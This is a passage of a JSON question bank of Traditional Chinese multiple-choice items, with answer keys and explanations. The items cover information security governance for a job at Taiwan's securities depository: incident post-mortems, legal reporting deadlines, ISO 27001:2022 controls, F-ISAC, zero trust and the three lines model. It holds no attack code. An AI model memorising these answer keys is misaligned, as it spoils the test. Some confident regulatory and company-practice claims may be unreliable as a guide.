            "content": "復原驗證包含：業務功能確認、弱點掃描複查、監控規則校準與白名單嚴格生效測試。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，逐步放行並加強監控。(B)(C)(D) 均不符合專業維運常規。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所核心系統復原嚴格遵從高可用與容災切換演練規範，落實安全回切驗證。"
          }
        ]
      }
    },
    {
      "id": 80,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "事件應變 (檢討階段)",
      "stem": "資安事件完全平息後召開之「事後檢討會議（Lessons Learned / Post-Mortem）」，其最關鍵的產出與目的為何？",
      "options": [
        {
          "label": "A",
          "text": "找出單一基層員工並公告給予嚴厲行政處分"
        },
        {
          "label": "B",
          "text": "產出根因分析報告 (RCA)、評估既有防護破綻、更新資安應變演練劇本 (Playbooks) 並將缺口納入次年資安預算改善計畫"
        },
        {
          "label": "C",
          "text": "向媒體宣稱公司從未發生任何資安事件以隱瞞事實"
        },
        {
          "label": "D",
          "text": "立刻解散資安部門"
        }
      ],
      "answer": "B",
      "analysis": "事後檢討旨在「從失敗中學習 (Blameless Post-Mortem)」，深入探討為什麼控制措施失效、監控為何出現盲點，藉以升級整體防禦體系。",
      "detailedExplanation": {
        "keyConcept": "事後檢討 (Lessons Learned) 的真正價值",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "會議產出應包含：技術 RCA 報告、通報時效審視、防禦工具盲點清單與組織流程優化里程碑。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 獵巫心態無助於技術改善。(B) 正確，根因分析與體系升級。(C) 違反重大資安通報法規。(D) 荒謬干擾項。"
          },
          {
            "title": "集保實務連結",
            "content": "集保於重大演練或事件後必定召開跨部門檢討會，持續修訂應變手冊與金管會通報程序。"
          }
        ]
      }
    },
    {
      "id": 81,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "金融法規與資安法",
      "stem": "依據行政院《資通安全責任等級分級辦法》，臺灣集中保管結算所（TDCC）因維運全國集中保管、登錄及結算交割等國家級核心金融關鍵基礎設施，其資通安全責任等級被核定為哪一級？",
      "options": [
        {
          "label": "A",
          "text": "A 級機關 (最高責任等級)"
        },
        {
          "label": "B",
          "text": "D 級機關 (一般偏鄉圖書館等級)"
        },
        {
          "label": "C",
          "text": "E 級機關 (完全無需任何資安人員)"
        },
        {
          "label": "D",
          "text": "Z 級機關"
        }
      ],
      "answer": "A",
      "analysis": "臺灣集保結算所是國家關鍵基礎設施 (CI) 核心周邊機構，依《資通安全法》明定為資通安全責任等級「A 級」公營或公設財團法人/特定非公務機關。",
      "detailedExplanation": {
        "keyConcept": "資通安全法責任等級 A 級規範",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "A 級機關肩負國家級資通安全重責，需配置專職資安長 (CISO)、資安專責部門與充足資安專職人員，並定期接受主管機關資安稽核。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，集保為標準 A 級機構。(B)(C)(D) 等級不符或不存在。"
          },
          {
            "title": "集保實務連結",
            "content": "本職缺（OA 及端點資安管理人員）即為滿足資安法 A 級機構專職資安維運與事件應變法定要求所招募。"
          }
        ]
      }
    },
    {
      "id": 82,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "金融法規與資安法",
      "stem": "針對資通安全責任等級「A 級」機關，資通安全管理法明確要求其核心資通系統與整體資安管理制度，必須導入並通過下列哪一項國際資訊安全管理系統認證？",
      "options": [
        {
          "label": "A",
          "text": "ISO/IEC 27001"
        },
        {
          "label": "B",
          "text": "ISO 9001"
        },
        {
          "label": "C",
          "text": "ISO 14001"
        },
        {
          "label": "D",
          "text": "ISO 45001"
        }
      ],
      "answer": "A",
      "analysis": "資安法明定 A 級機關應導入 ISO/IEC 27001 等國際標準，且驗證範圍應涵蓋核心資通系統，並持續維持證書有效性。",
      "detailedExplanation": {
        "keyConcept": "A 級機關 ISO 27001 強制驗證規範",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "ISO 27001 驗證確保組織具備完整的 ISMS 風險管理機制、內部稽核與管理審查流程。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，ISO 27001 資訊安全管理系統。(B) 品質管理。(C) 環境管理。(D) 職業安全衛生。"
          },
          {
            "title": "集保實務連結",
            "content": "臺灣集保結算所已連續多年通過 ISO 27001 與 ISO 22301 (營運持續管理) 雙重國際權威驗證。"
          }
        ]
      }
    },
    {
      "id": 83,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "金融法規與資安法",
      "stem": "依據我國《資通安全管理法》及金管會規範，金融關鍵基礎設施或 A 級機關發生「重大資通安全事件（第三級或第四級事件）」時，應於知悉後多久時間內，向主管機關完成法定通報？",
      "options": [
        {
          "label": "A",
          "text": "知悉後 30 分鐘內"
        },
        {
          "label": "B",
          "text": "知悉後 7 個工作天內"
        },
        {
          "label": "C",
          "text": "知悉後 1 個月內"
        },
        {
          "label": "D",
          "text": "一年後的股東常會上通報即可"
        }
      ],
      "answer": "A",
      "analysis": "資安法及金管會規定：發生第一級或第二級資安事件應於 1 小時內通報；第三級或第四級重大資安事件則必須嚴格於「30 分鐘內」完成法定初報！",
      "detailedExplanation": {
        "keyConcept": "重大資安事件 30 分鐘法定通報時效",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "第三級事件涉及關鍵基礎設施中斷或國家安全核心機密遭竊，30 分鐘通報時限是金融維運團隊不可逾越的法規紅線。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，30 分鐘內。(B)(C)(D) 均嚴重違法超時。"
          },
          {
            "title": "集保實務連結",
            "content": "集保建立 24 小時 SOC 監控與值班制度，確保重大異常於 30 分鐘內通報金管會證期局與 F-ISAC。"
          }
        ]
      }
    },
    {
      "id": 84,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "金融資安政策",
      "stem": "金融監督管理委員會（金管會）推動之「金融資安行動方案 2.0」，其四大核心策略不包含下列何者？",
      "options": [
        {
          "label": "A",
          "text": "深化資安文化，重視個資保護與合規治理"
        },
        {
          "label": "B",
          "text": "精進資安治理，強化資安專責架構與資源投入"
        },
        {
          "label": "C",
          "text": "加強資安聯防，擴大 F-ISAC 情資共享與應變演練"
        },
        {
          "label": "D",
          "text": "全面取消所有密碼與防毒軟體以徹底節省維護預算"
        }
      ],
      "answer": "D",
      "analysis": "金融資安行動方案 2.0 涵蓋 4 大核心策略、40 條推動措施，旨在強化金融機構之數位營運韌性；(D) 完全違背行動方案精神。",
      "detailedExplanation": {
        "keyConcept": "金管會金融資安行動方案 2.0 策略核心",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "包含：擴大資安長組織編制、落實零信任 (ZTA) 架構、強化雲端與委外資安治理、深化攻防演練與第三方供應鏈管理。"
          },
          {
            "title": "選項辨析",
            "content": "(A)(B)(C) 均為行動方案 2.0 核心策略。(D) 破壞資安之荒謬選項。"
          },
          {
            "title": "集保實務連結",
            "content": "集保積極落實金融資安行動方案 2.0 諸項要求，此職缺即是落實端點與 OA 資安深化的重要佈局。"
          }
        ]
      }
    },
    {
      "id": 85,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "金融資安聯防",
      "stem": "為提升金融市場整體抵禦網路威脅之韌性，金管會推動成立的「金融資安資訊分享與分析中心」官方簡稱為何？",
      "options": [
        {
          "label": "A",
          "text": "F-ISAC (Financial Information Sharing and Analysis Center)"
        },
        {
          "label": "B",
          "text": "FDA (Food and Drug Administration)"
        },
        {
          "label": "C",
          "text": "FIFA (國際足球總會)"
        },
        {
          "label": "D",
          "text": "NASA (美國國家航空暨太空總署)"
        }
      ],
      "answer": "A",
      "analysis": "F-ISAC 是臺灣金融機構進行威脅情資交換、弱點預警通報與跨行資安事件協同聯防的核心官方平台。",
      "detailedExplanation": {
        "keyConcept": "金融資安資訊分享與分析中心 (F-ISAC)",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "會員包含銀行、證券、期貨、保險與集保等周邊單位，每日交換 IoC 惡意指標與最新釣魚手法。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，F-ISAC。(B) 食品藥物管理署。(C) 足球組織。(D) 太空署。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所為 F-ISAC 資深核心會員，負責證券集中市場之威脅情資接收與情資回饋。"
          }
        ]
      }
    },
    {
      "id": 86,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "金融資安聯防",
      "stem": "在金融資安聯防生態系中，專責提供金融機構即時監控數據匯流分析與重大攻擊事件緊急現場協調應變的專業團隊分別為？",
      "options": [
        {
          "label": "A",
          "text": "F-SOC (金融資安監控中心) 與 F-CERT (金融電腦緊急應變團隊)"
        },
        {
          "label": "B",
          "text": "F-16 戰鬥機中隊"
        },
        {
          "label": "C",
          "text": "NCC 國家通訊傳播委員會客服組"
        },
        {
          "label": "D",
          "text": "警察局交通違規告發科"
        }
      ],
      "answer": "A",
      "analysis": "F-SOC 統籌跨機構安全日誌與威脅獵捕，F-CERT 則在發生重大資安事件時提供技術鑑定與跨行圍堵支援，與 F-ISAC 形成金融資安鐵三角。",
      "detailedExplanation": {
        "keyConcept": "F-ISAC / F-SOC / F-CERT 三位一體聯防體系",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "三者分工：ISAC 重情資分享，SOC 重全天候監控關聯，CERT 重突發重大事件攻防協處。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，F-SOC 與 F-CERT。(B)(C)(D) 與金融資安無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保資安團隊定期與 F-CERT 進行通報與阻斷演練，確保管道隨時通暢。"
          }
        ]
      }
    },
    {
      "id": 87,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "營運持續管理 (BCP)",
      "stem": "在金融業業務持續運作計畫（BCP）與災難復原（DR）指標中，定義「系統自災難發生至業務系統恢復正常運作所容許的最長中斷時間」的指標簡稱為？",
      "options": [
        {
          "label": "A",
          "text": "復原時間目標 (Recovery Time Objective, RTO)"
        },
        {
          "label": "B",
          "text": "復原點目標 (Recovery Point Objective, RPO)"
        },
        {
          "label": "C",
          "text": "投資報酬率 (ROI)"
        },
        {
          "label": "D",
          "text": "平均故障間隔 (MTBF)"
        }
      ],
      "answer": "A",
      "analysis": "RTO 衡量的是「時間 (Time)」，即系統可以當機多久；RPO 衡量的是「資料量/時間點 (Data/Point)」，即災難發生時最多能容忍損失多少時間的資料。",
      "detailedExplanation": {
        "keyConcept": "RTO 與 RPO 災難復原指標解析",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "集保核心交易結算系統通常要求極度嚴格的指標（例如 RTO < 2 小時，RPO 趨近於 0），以防交易結算失誤引發金融秩序動盪。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，RTO 為復原時間。(B) RPO 為資料復原點。(C) 財務指標。(D) 硬體可靠度指標。"
          },
          {
            "title": "集保實務連結",
            "content": "集保設有異地備援機房 (DR Site)，每年辦理多次無預警切換演練，確保 RTO/RPO 達標。"
          }
        ]
      }
    },
    {
      "id": 88,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "金融安全基準",
      "stem": "根據金管會《金融機構資訊系統安全防護基準》，針對使用者操作端點與內部系統，當使用者連線逾時且未有任何操作動作時，系統應強制採取何種安全處置？",
      "options": [
        {
          "label": "A",
          "text": "自動執行螢幕鎖定或強制使用者中斷連線（登出），通常限制閒置時間不得超過 10 至 15 分鐘"
        },
        {
          "label": "B",
          "text": "自動發送一封電子郵件給全體董事長"
        },
        {
          "label": "C",
          "text": "自動將螢幕亮度調至最亮並播放警報音樂"
        },
        {
          "label": "D",
          "text": "保持連線永不斷線以方便員工次日繼續使用"
        }
      ],
      "answer": "A",
      "analysis": "閒置逾時鎖定是防範「未授權實體存取（Walk-by Attack）」的最基礎控制措施，防止員工離座時遭有心人士偷看或盜用終端操作交易。",
      "detailedExplanation": {
        "keyConcept": "終端閒置逾時鎖定安全規範",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "金融機構透過 Active Directory GPO 強制派發螢幕保護程式密碼保護原則，設定閒置 10 或 15 分鐘自動鎖定螢幕。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，標準合規處置措施。(B)(C)(D) 荒謬或違反法規。"
          },
          {
            "title": "集保實務連結",
            "content": "集保全體 OA 個人電腦透過 GPO 統一鎖定 15 分鐘閒置保護，且解鎖必須輸入 AD 密碼或 Smart Card。"
          }
        ]
      }
    },
    {
      "id": 89,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "特權帳號規範",
      "stem": "根據金融機構安全加固規範，針對具備高權限之系統管理員帳號（如 Domain Admin、root），其密碼複雜度與管控措施通常不包含下列何者？",
      "options": [
        {
          "label": "A",
          "text": "密碼長度至少應達 12 碼或 16 碼以上，且混合大小寫英文、數字與特殊符號"
        },
        {
          "label": "B",
          "text": "強制定期輪更（如每 90 天變更一次），且不得使用與前數代相同之密碼歷史"
        },
        {
          "label": "C",
          "text": "允許三位管理員共同共用同一組 administrator 帳號與密碼，以利工作交接"
        },
        {
          "label": "D",
          "text": "嚴禁將明文密碼寫在螢幕便條紙上，並強制啟用多因子認證 (MFA)"
        }
      ],
      "answer": "C",
      "analysis": "特權帳號嚴禁「共用帳號 (Shared Account)」，必須一人一帳號，確保所有特權操作軌跡具備不可否認性（Non-repudiation）與可歸責性。",
      "detailedExplanation": {
        "keyConcept": "金融業特權帳號安全管理原則",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "共用帳號會導致審計日誌無法釐清究竟是哪一位人員執行的指令，是金融金檢與資安稽核的必罰重大缺失。"
          },
          {
            "title": "選項辨析",
            "content": "(A)(B)(D) 均為法規必備要求。(C) 嚴重違規行為，即為本題所選。"
          },
          {
            "title": "集保實務連結",
            "content": "集保系統嚴格推行管理員「實名制帳號」，徹底杜絕共用帳號弊端。"
          }
        ]
      }
    },
    {
      "id": 90,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "ISO 27001 標準",
      "stem": "最新版 ISO/IEC 27001:2022 資訊安全管理標準中，其附錄 A（Annex A）的控制措施進行了重大整併，由舊版的 14 個章節 114 項控制措施，整併為四大主體（Themes）共幾項控制措施？",
      "options": [
        {
          "label": "A",
          "text": "四大主體共 93 項控制措施 (組織、人員、實體、技術控制項)"
        },
        {
          "label": "B",
          "text": "十大主體共 500 項控制措施"
        },
        {
          "label": "C",
          "text": "僅剩 2 項控制措施"
        },
        {
          "label": "D",
          "text": "全數廢除，不設任何控制措施"
        }
      ],
      "answer": "A",
      "analysis": "ISO 27001:2022 是近年全球企業資安改版重頭戲，精準劃分為：Organizational (37項)、People (8項)、Physical (14項)、Technological (34項) 共 93 項控制措施。",
      "detailedExplanation": {
        "keyConcept": "ISO/IEC 27001:2022 轉版結構變革",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "新版更導入了 5 種屬性標籤（控制類型、資訊安全特性、網路安全概念、營運能力、安全領域），大幅提升與 NIST CSF 的對應能力。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，四大主題 93 項。(B)(C)(D) 數字均錯誤。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所已全面完成 ISO 27001:2022 轉版稽核驗證，新進資安人員需熟稔 93 項控制項要求。"
          }
        ]
      }
    },
    {
      "id": 91,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "ISO 27001:2022 新控制項",
      "stem": "在 ISO/IEC 27001:2022 新增的 11 項關鍵控制措施中，特別規範企業應對機敏資料傳輸與儲存進行偵測以防範未授權流出的是哪一項控制措施？",
      "options": [
        {
          "label": "A",
          "text": "A.8.12 Data leakage prevention (資料外洩防範, DLP)"
        },
        {
          "label": "B",
          "text": "A.5.1 資訊安全政策"
        },
        {
          "label": "C",
          "text": "A.7.1 實體安全邊界"
        },
        {
          "label": "D",
          "text": "A.6.2 行動裝置作業"
        }
      ],
      "answer": "A",
      "analysis": "A.8.12 要求組織必須在網路通道、端點設備與雲端服務中部署技術性措施（DLP），辨識並阻止機敏資訊未經授權之外洩。",
      "detailedExplanation": {
        "keyConcept": "ISO 27001:2022 A.8.12 資料外洩防範規範",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "端點 DLP 涵蓋：限制 USB 寫入、攔截敏感關鍵字上傳至個人網盤、郵件附件掃描與機敏資料遮罩。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，A.8.12 DLP。(B) 政策。(C) 實體邊界。(D) 舊版行動控制項。"
          },
          {
            "title": "集保實務連結",
            "content": "集保推動端點 DLP 與內容辨識專案，即為落實 A.8.12 控制項的最佳佐證。"
          }
        ]
      }
    },
    {
      "id": 92,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "ISO 27001:2022 新控制項",
      "stem": "ISO/IEC 27001:2022 新增控制措施 A.8.28「Secure coding（安全程式設計）」，其核心要求為下列何者？",
      "options": [
        {
          "label": "A",
          "text": "軟體開發應遵循安全編碼原則、導入原始碼弱點掃描 (SAST)、第三方套件漏洞檢測 (SCA) 與安全性測試，降低軟體安全弱點"
        },
        {
          "label": "B",
          "text": "要求程式設計師只用原子筆在筆記本上手寫程式碼"
        },
        {
          "label": "C",
          "text": "禁止軟體進行任何安全更新"
        },
        {
          "label": "D",
          "text": "所有的軟體都必須公開發布至拍賣網站"
        }
      ],
      "answer": "A",
      "analysis": "A.8.28 強調安全軟體開發生命週期 (SSDLC) 與 DevSecOps，防範注入、越權存取與使用不安全開源套件引發的供應鏈危機。",
      "detailedExplanation": {
        "keyConcept": "ISO 27001:2022 A.8.28 安全程式設計規範",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "包括建立安全編碼標準、導入靜態與動態掃描 (SAST/DAST)、版本控制與金鑰外洩防護 (Secret Scanning)。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，安全程式碼開發標準。(B)(C)(D) 與資安規範無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保自研與委外軟體全面落實 SSDLC 與源碼檢測，確保金融交易軟體無漏洞。"
          }
        ]
      }
    },
    {
      "id": 93,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "金融安全基準",
      "stem": "根據金管會《金融機構資訊系統安全防護基準》及資通安全法規定，金融機構針對核心網路設備、主機系統及對外網站，辦理「弱點掃描（Vulnerability Assessment）」與「滲透測試（Penetration Testing）」的法定頻率為何？",
      "options": [
        {
          "label": "A",
          "text": "至少每年辦理一次"
        },
        {
          "label": "B",
          "text": "每五十年辦理一次"
        },
        {
          "label": "C",
          "text": "只要系統沒當機就永遠不用辦理"
        },
        {
          "label": "D",
          "text": "每天每小時辦理一次"
        }
      ],
      "answer": "A",
      "analysis": "法規明定金融機構核心系統與外網服務，每年至少辦理一次弱點掃描與滲透測試；重大架構變更或改版時亦應及時複測。",
      "detailedExplanation": {
        "keyConcept": "金融機構弱點掃描與滲透測試法定週期",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "弱點掃描由工具自動化探測已知 CVE 漏洞；滲透測試由合格資安白帽專家模擬黑客思維嘗試突破，兩者互補以驗證縱深防禦實效。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，至少每年一次。(B)(C) 違法缺失。(D) 嚴重干擾營運之不切實際選項。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所每年定期委由第三方專業資安顧問執行高規格紅隊滲透測試與弱點掃描。"
          }
        ]
      }
    },
    {
      "id": 94,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "社交工程防禦",
      "stem": "金融機構每年應對全體在職員工（包含約聘與委外駐點人員）定期辦理「社交工程防制演練（電子郵件釣魚測試）」，金管會標準通常要求每年至少辦理幾次？",
      "options": [
        {
          "label": "A",
          "text": "至少每年兩次（上半年與下半年各一次）"
        },
        {
          "label": "B",
          "text": "每十年辦理一次即可"
        },
        {
          "label": "C",
          "text": "完全禁止辦理以免員工不開心"
        },
        {
          "label": "D",
          "text": "只要寄一封感謝信就算完成"
        }
      ],
      "answer": "A",
      "analysis": "金管會要求金融機構每年至少執行兩次社交工程演練，測試員工對釣魚信件的警覺性（點擊率需低於標準值，未達標者需強制接受補訓）。",
      "detailedExplanation": {
        "keyConcept": "金融業社交工程演練標準程序",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "演練信件模擬時事（如年終獎金、調薪通知、公文簽核等），測試同仁是否具備防範可疑連結與附件的警覺心。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，每年至少兩次。(B)(C)(D) 不合規。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所嚴格執行全員釣魚防制演練，並將成績納入部門與同仁資安考核指標。"
          }
        ]
      }
    },
    {
      "id": 95,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "資安演練模式",
      "stem": "在現代關鍵基礎設施（CI）防護中，為同時驗證防守方的偵測反應速度，並讓攻擊方（紅隊 Red Team）與防禦方（藍隊 Blue Team）緊密即時交流、共同梳理規則盲點的協同演練模式稱為？",
      "options": [
        {
          "label": "A",
          "text": "紫隊演練 (Purple Teaming)"
        },
        {
          "label": "B",
          "text": "綠隊演練"
        },
        {
          "label": "C",
          "text": "黃隊演練"
        },
        {
          "label": "D",
          "text": "黑隊演練"
        }
      ],
      "answer": "A",
      "analysis": "Purple Team 是現代高階資安演習的精華，打破紅藍兩隊各自為政的隔閡，紅隊展示攻擊手法的同時，藍隊現場調校 EDR 與 SIEM 規則，達成最大安全效益。",
      "detailedExplanation": {
        "keyConcept": "紫隊協同 (Purple Teaming) 機制價值",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "紅隊專注攻擊突破 (Offense)，藍隊專注偵測圍堵 (Defense)，紫隊則是攻防合一的協調機制，迅速修補資安盲區。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，紫隊演練。(B)(C)(D) 非國際標準攻防演習術語。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在年度資安演訓中導入紫隊協作概念，針對特定 APT 劇本實施實彈偵測校準。"
          }
        ]
      }
    },
    {
      "id": 96,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "委外安全治理",
      "stem": "金融機構將資通安全或資訊系統委外由第三方廠商維運開發時，依金管會委外資安規範，受託機構（廠商）之資安防護水準應如何規範？",
      "options": [
        {
          "label": "A",
          "text": "受託機構之資安防護水準不得低於委託金融機構本身所要求之標準，且金融機構保有實地稽核權"
        },
        {
          "label": "B",
          "text": "廠商完全不需要遵守任何資安規範，所有責任由實習生承擔"
        },
        {
          "label": "C",
          "text": "委外契約中不得提及任何保密條款"
        },
        {
          "label": "D",
          "text": "廠商可以將客戶機敏資料任意轉賣給第三方"
        }
      ],
      "answer": "A",
      "analysis": "「責任不因委外而免除」是金融委外監管的核心鐵律。委外契約必須載明資安標準、保密協定、稽核權及事故通報責任。",
      "detailedExplanation": {
        "keyConcept": "金融機構資訊作業委外安全管理要點",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "委託方需定期對廠商執行實地資安查核，並管控廠商駐點工程師的帳號權限與遠端存取通道。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，防護標準不低於委託方且具稽核權。(B)(C)(D) 均屬重大違法違規。"
          },
          {
            "title": "集保實務連結",
            "content": "集保對所有委外協力廠商簽署嚴格資安保密協定 (NDA)，並實施遠端連線專屬跳板機與全程錄影監控。"
          }
        ]
      }
    },
    {
      "id": 97,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "個人資料保護",
      "stem": "根據我國《個人資料保護法》(PDPA)，金融機構在蒐集、處理或利用客戶與投資人之個人資料時，所必須遵循之核心原則為何？",
      "options": [
        {
          "label": "A",
          "text": "應尊重當事人之權益，依誠實及信用方法為之，不得逾越特定目的之必要範圍，並應與蒐集之目的具有合理關聯（比例原則）"
        },
        {
          "label": "B",
          "text": "只要取得電話號碼，即可永久向全世界免費散布該個資"
        },
        {
          "label": "C",
          "text": "個資外洩時一律不需通知當事人"
        },
        {
          "label": "D",
          "text": "個人資料完全不需採取任何安全維護措施"
        }
      ],
      "answer": "A",
      "analysis": "個資法核心在於「特定目的必要範圍內（最小化原則）」與「採取適當之安全維護措施」，一旦發生個資外洩，機關需負擔損害賠償與法定通報責任。",
      "detailedExplanation": {
        "keyConcept": "個人資料保護法核心合規要求",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "金融機構在 OA 端點、資料庫與備份系統中，均須對身分證號、銀行帳號等機敏個資落實遮罩、加密與權限控管。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，完整體現個資法第 5 條之比例與誠信原則。(B)(C)(D) 均為違法。"
          },
          {
            "title": "集保實務連結",
            "content": "集保掌管全台數千萬集保投資人帳戶隱私，OA 端點全面導入個人資料盤點工具與防外洩防護。"
          }
        ]
      }
    },
    {
      "id": 98,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "零信任推動藍圖",
      "stem": "金管會在推動金融機構導入「零信任架構（ZTA）」之政策藍圖中，明確指示金融機構應依據風險等級，循序推動落實的「三大核心鑑別與信任面向」為何？",
      "options": [
        {
          "label": "A",
          "text": "身分鑑別 (Identity)、設備鑑別 (Device)、信任推斷 (Trust Inference)"
        },
        {
          "label": "B",
          "text": "網路速度、螢幕尺寸、滑鼠廠牌"
        },
        {
          "label": "C",
          "text": "冷氣溫度、辦公桌高低、椅子軟硬"
        },
        {
          "label": "D",
          "text": "股票代碼、開盤指數、收盤價格"
        }
      ],
      "answer": "A",
      "analysis": "金管會零信任三大核心面向：(1) 身分鑑別（推動 FIDO2 無密碼/強固 MFA）；(2) 設備鑑別（綁定合格受控端點）；(3) 信任推斷（持續動態風險評估）。",
      "detailedExplanation": {
        "keyConcept": "金管會金融零信任三大面向藍圖",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "三者相輔相成，唯有身分通過抗釣魚驗證、設備健康度合規且當前行為無異常信任風險，方得存取關鍵金融資源。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，身分、設備、信任推斷。(B)(C)(D) 均為非資安技術面向。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所之零信任架構全面依循金管會三大面向藍圖分階段導入與落地。"
          }
        ]
      }
    },
    {
      "id": 99,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "營業秘密與資產管理",
      "stem": "OA 辦公端點由公司採購配發給同仁使用，根據《營業秘密法》與企業資安管理辦法，同仁在公務電腦上因職務產出之業務報告、程式原始碼及客戶檔案，其財產權利歸屬為何？",
      "options": [
        {
          "label": "A",
          "text": "完全屬於公司資產，員工離職時應完整辦理移交並嚴禁私自備份攜出，公司得依法進行必要的資安審計與合規監控"
        },
        {
          "label": "B",
          "text": "屬於員工個人私有財產，員工離職時可將硬碟格式化帶走"
        },
        {
          "label": "C",
          "text": "屬於公開財產，任何人均可任意在網路上下載販售"
        },
        {
          "label": "D",
          "text": "屬於電腦製造商所有"
        }
      ],
      "answer": "A",
      "analysis": "公務設備與職務產出之智慧財產權與營業秘密均屬雇主所有，員工個人負有保護營業秘密之法定義務，任意轉傳攜出將承擔刑事與民事責任。",
      "detailedExplanation": {
        "keyConcept": "公務端點資產所有權與營業秘密保護",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "端點 DLP 監控、隨身碟寫入管制與離職清查，是企業合法捍衛公司營業秘密的必要手段。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，公司資產且嚴格管制攜出。(B) 觸犯背信與毀損罪。(C)(D) 不合法律事實。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在 OA 端點部署資訊安全監控機制，明確公告資產所有權歸屬並嚴防機敏數據外流。"
          }
        ]
      }
    },
    {
      "id": 100,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "資安治理架構",
      "stem": "在現代公司治理架構中，內部控制之「三道防線模型（Three Lines Model）」廣泛應用於金融業。集保結算所之「資安專責部門（資安長 / 資訊安全處）」在三道防線中主要扮演何種角色？",
      "options": [
        {
          "label": "A",
          "text": "第二道防線：負責制定資安政策、監督與風險評估，協助並監督第一道業務與維運單位落實資安防護"
        },
        {
          "label": "B",
          "text": "第一道防線之業務推廣人員"
        },
        {
          "label": "C",
          "text": "第三道防線之獨立內部稽核部門"
        },
        {
          "label": "D",
          "text": "完全不屬於公司編制之外部路人"
        }
      ],
      "answer": "A",
      "analysis": "三道防線劃分：第一道防線為日常營運與 IT 系統維運單位；第二道防線為風險管理與資安專責部門（監督與政策制定）；第三道防線為獨立之內部稽核室（客觀查核評價）。",
      "detailedExplanation": {
        "keyConcept": "內部控制三道防線模型與資安職責",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "資安專責部門具備獨立性，直屬於總經理或董事會資安長，負責跨部門監督第一線業務與 IT 單位落實安全措施。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，資安專責單位為第二道防線。(B) 為第一道業務維運。(C) 第三道為稽核室。(D) 荒謬選項。"
          },
          {
            "title": "集保實務連結",
            "content": "本職缺隸屬於集保資安維運管理團隊，發揮第二道防線之端點安全監控與防護落地功能。"
          }
        ]
      }
    },
    {
      "id": 101,
      "type": "mcq",
      "category": "win",
      "categoryName": "Windows 系統管理與 VMware",
      "tag": "Windows Server 基礎 (DNS)",
      "stem": "在 Active Directory 整合型 DNS 區域（Active Directory-Integrated DNS Zone）中，相較於傳統標準主要區域（Standard Primary Zone），其最重要的優勢為？",
      "options": [
